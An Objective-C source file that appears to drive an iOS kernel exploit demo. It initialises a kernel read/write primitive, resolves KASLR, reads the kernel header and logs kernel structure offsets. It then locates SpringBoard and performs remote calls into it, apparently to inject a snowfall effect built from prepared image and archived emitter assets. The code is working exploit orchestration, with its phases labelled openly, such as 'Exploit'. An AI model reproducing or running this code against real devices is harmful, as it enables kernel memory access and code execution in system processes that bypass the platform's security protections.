#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <QuartzCore/QuartzCore.h>
#import <mach-o/loader.h>
#import <sys/sysctl.h>

static DemoLogSink gDemoLogSink;
static NSLock *gDemoLogSinkLock;

static void DemoEnsureLogSinkLock(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gDemoLogSinkLock = [[NSLock alloc] init];
    });
}

void DemoSetLogSink(DemoLogSink sink)
{
    DemoEnsureLogSinkLock();
    [gDemoLogSinkLock lock];
    gDemoLogSink = sink ? [sink copy] : nil;
    [gDemoLogSinkLock unlock];
}

static void DemoNotifyLog(NSString *line)
{
    DemoEnsureLogSinkLock();
    [gDemoLogSinkLock lock];
    DemoLogSink sink = gDemoLogSink;
    [gDemoLogSinkLock unlock];
    if (sink) sink(line);
}

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @synchronized (handle) {
        @try {
            [handle writeData:data];
            [handle synchronizeFile];
        } @catch (__unused NSException *exception) {
        }
    }
    DemoNotifyLog(line);
}

void DemoLogLine(NSString *line)
{
    if (line.length == 0) return;
    DemoLog(line);
}

static NSString *DemoSysctlString(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0)
        return @"?";
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0)
        return @"?";
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

NSString *DemoDeviceMachine(void)
{
    return DemoSysctlString("hw.machine");
}

NSString *DemoDeviceBuild(void)
{
    return DemoSysctlString("kern.osversion");
}

static char gDemoSnowTextPath[512] = {0};
static char gDemoSnowCellConfigPath[512] = {0};

const char *DemoSnowTextPath(void)
{
    return gDemoSnowTextPath;
}

const char *DemoSnowCellConfigPath(void)
{
    return gDemoSnowCellConfigPath;
}

void DemoPrepareSnowAssets(void)
{
    if (gDemoSnowTextPath[0] && gDemoSnowCellConfigPath[0]) return;
    NSArray<NSString *> *paths = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    if (!paths.count) return;
    NSString *textPath = [paths.firstObject
        stringByAppendingPathComponent:@"snow-xiaohejs.png"];
    NSString *cellPath = [paths.firstObject
        stringByAppendingPathComponent:@"snow-cell.archive"];
    const char *textC = textPath.fileSystemRepresentation;
    const char *cellC = cellPath.fileSystemRepresentation;
    if (!textC || !cellC) return;
    snprintf(gDemoSnowTextPath, sizeof(gDemoSnowTextPath), "%s", textC);
    snprintf(gDemoSnowCellConfigPath, sizeof(gDemoSnowCellConfigPath), "%s",
             cellC);

    UIGraphicsImageRendererFormat *format =
        [UIGraphicsImageRendererFormat defaultFormat];
    format.scale = 1.0;
    format.opaque = NO;
    UIGraphicsImageRenderer *renderer =
        [[UIGraphicsImageRenderer alloc] initWithSize:CGSizeMake(24, 24)
                                               format:format];
    UIImage *flake = [UIImage systemImageNamed:@"snowflake"];
    if (flake) {
        flake = [flake imageWithTintColor:[UIColor whiteColor]
                            renderingMode:UIImageRenderingModeAlwaysOriginal];
    }
    UIImage *image = [renderer imageWithActions:^(
        UIGraphicsImageRendererContext *context) {
        (void)context;
        if (flake) {
            [flake drawInRect:CGRectMake(1, 1, 22, 22)];
            return;
        }
        UIFont *font = [UIFont systemFontOfSize:20.0
                                        weight:UIFontWeightSemibold];
        NSDictionary<NSAttributedStringKey, id> *attributes = @{
            NSFontAttributeName: font,
            NSForegroundColorAttributeName: [UIColor whiteColor],
        };
        NSString *text = @"\u2744";
        CGSize size = [text sizeWithAttributes:attributes];
        [text drawAtPoint:CGPointMake((24.0 - size.width) / 2.0,
                                      (24.0 - size.height) / 2.0)
           withAttributes:attributes];
    }];
    NSData *png = image ? UIImagePNGRepresentation(image) : nil;
    BOOL pngOK = png && [png writeToFile:textPath atomically:YES];
    NSData *cellArchive = nil;
    @try {
        CAEmitterCell *cell = [CAEmitterCell emitterCell];
        cell.birthRate = 8.0f;
        cell.lifetime = 9.0f;
        cell.lifetimeRange = 2.0f;
        cell.velocity = 60.0f;
        cell.velocityRange = 30.0f;
        cell.emissionLongitude = 1.5707963267948966;
        cell.emissionRange = 0.6f;
        cell.yAcceleration = 20.0f;
        cell.scale = 0.35f;
        cell.scaleRange = 0.12f;
        cell.spin = 0.2f;
        cell.spinRange = 0.8f;
        cell.alphaSpeed = -0.08f;
        cell.contentsScale = 3.0f;
        cellArchive = [NSKeyedArchiver archivedDataWithRootObject:cell];
        if (cellArchive) {
            id restored = [NSKeyedUnarchiver unarchiveObjectWithData:cellArchive];
            if (![restored isKindOfClass:[CAEmitterCell class]]) cellArchive = nil;
        }
    } @catch (__unused NSException *exception) {
        cellArchive = nil;
    }
    BOOL cellOK = cellArchive &&
        [cellArchive writeToFile:cellPath atomically:YES];
    DemoLog([NSString stringWithFormat:
        @"SNOWASSETS image=%d png=%lu cell=%d archive=%lu", pngOK ? 1 : 0,
        (unsigned long)png.length, cellOK ? 1 : 0,
        (unsigned long)cellArchive.length]);
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuoOperation(BOOL runOverlay,
                            void (^report)(DemoPhase),
                            pid_t *remotePID)
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached && runOverlay) {
        passed = krw_duo_remote_call(^(NSInteger stage) {
            if (report) ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    } else if (attached) {
        passed = krw_duo_getpid(remotePID, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo %@ failed: %@",
            runOverlay ? @"RemoteCall" : @"getpid",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    return RunDuoOperation(YES, report, NULL);
}

static BOOL RunLegacy(void (^report)(DemoPhase))
{
    if (!rc_compat_init()) {
        DemoLog(@"legacy compatibility layout is unavailable");
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void KRWSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        KRWInfo info = {0};
        NSString *layoutError = nil;
        uint32_t magic = 0;
        const RCDemoLayout *layout = NULL;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        info = krw_info();
        if (!krw_uses_socket_carrier()) {
            DemoLog(@"KRW SELFTEST socket carrier is not active");
            goto cleanup;
        }
        if (krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) !=
                KRWStatusOK || magic != MH_MAGIC_64) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST kernel header read failed: magic=%#x error=%@",
                magic, krw_last_error()]);
            goto cleanup;
        }
        if (!RCDemoResolveTarget(&layoutError) ||
            !(layout = RCDemoCurrentLayout())) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST layout failed: %@",
                layoutError ?: @"unknown error"]);
            goto cleanup;
        }
        DemoLog([NSString stringWithFormat:
            @"KRW SELFTEST PASS va=%u tro=%#x ast=%#x ctid=%#x guard=%#x action=%#x carrier=socket",
            layout->kernel_va_bits, layout->thread_t_tro,
            layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->exception_action_size]);
        passed = YES;

cleanup:;
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RCGetPIDSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        NSString *layoutError = nil;
        pid_t remotePID = -1;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        if (!RCDemoResolveTarget(&layoutError) ||
            RCDemoCurrentTarget() != RCDemoTargetDuo) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID layout failed: %@",
                layoutError ?: @"42-bit Duo layout is unavailable"]);
            goto cleanup;
        }

        passed = RunDuoOperation(NO, nil, &remotePID);
        if (passed) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID SELFTEST PASS pid=%d carrier=socket", remotePID]);
        }

cleanup:;
        if (krw_duo_worker_io_quarantined()) {
            DemoLog(@"RC GETPID cleanup quarantined the worker; app retained and reboot required");
            return;
        }
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW cleanup after initialization failure failed: %@",
                    krw_last_error()]);
            }
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *layoutError = nil;
        if (!RCDemoResolveTarget(&layoutError)) {
            DemoLog([NSString stringWithFormat:
                @"RemoteCall layout resolution failed: %@",
                layoutError ?: @"unknown error"]);
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        BOOL duoRemoteCall = target == RCDemoTargetDuo;
        const RCDemoLayout *layout = RCDemoCurrentLayout();
        DemoLog([NSString stringWithFormat:
            @"RemoteCall layout=%@ va=%u proc_ro=%#x task=%#x threads=%#x "
             "tro=%#x ast=%#x ctid=%#x guard=%#x ipc=%#x/%#x/%#x name=%#x(%u)",
            duoRemoteCall ? @"duo" : @"legacy", layout->kernel_va_bits,
            layout->proc_ro, layout->proc_ro_task, layout->task_threads,
            layout->thread_t_tro, layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->task_itk_space,
            layout->ipc_space_table,
            layout->ipc_port_kobject, layout->proc_name[0],
            layout->proc_name_count]);

        pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
        if (springBoardPID <= 1) {
            DemoLog(@"SpringBoard process lookup failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }
        DemoLog([NSString stringWithFormat:@"SpringBoard pid=%d",
            springBoardPID]);

        if (!duoRemoteCall && !RCBulkSessionAdmit(&layoutError)) {
            DemoLog(layoutError ?: @"bulk session admission failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        BOOL passed = duoRemoteCall ? RunDuo(report) : RunLegacy(report);
        // Demo suspends and exits after Done. Restore the socket's six kernel
        // queue words before that exit; closing the live socket cannot do it.
        if (duoRemoteCall && krw_duo_worker_io_quarantined()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe worker");
            passed = NO;
        } else if (!duoRemoteCall && rc_session_unsafe()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe mutex; reboot required");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
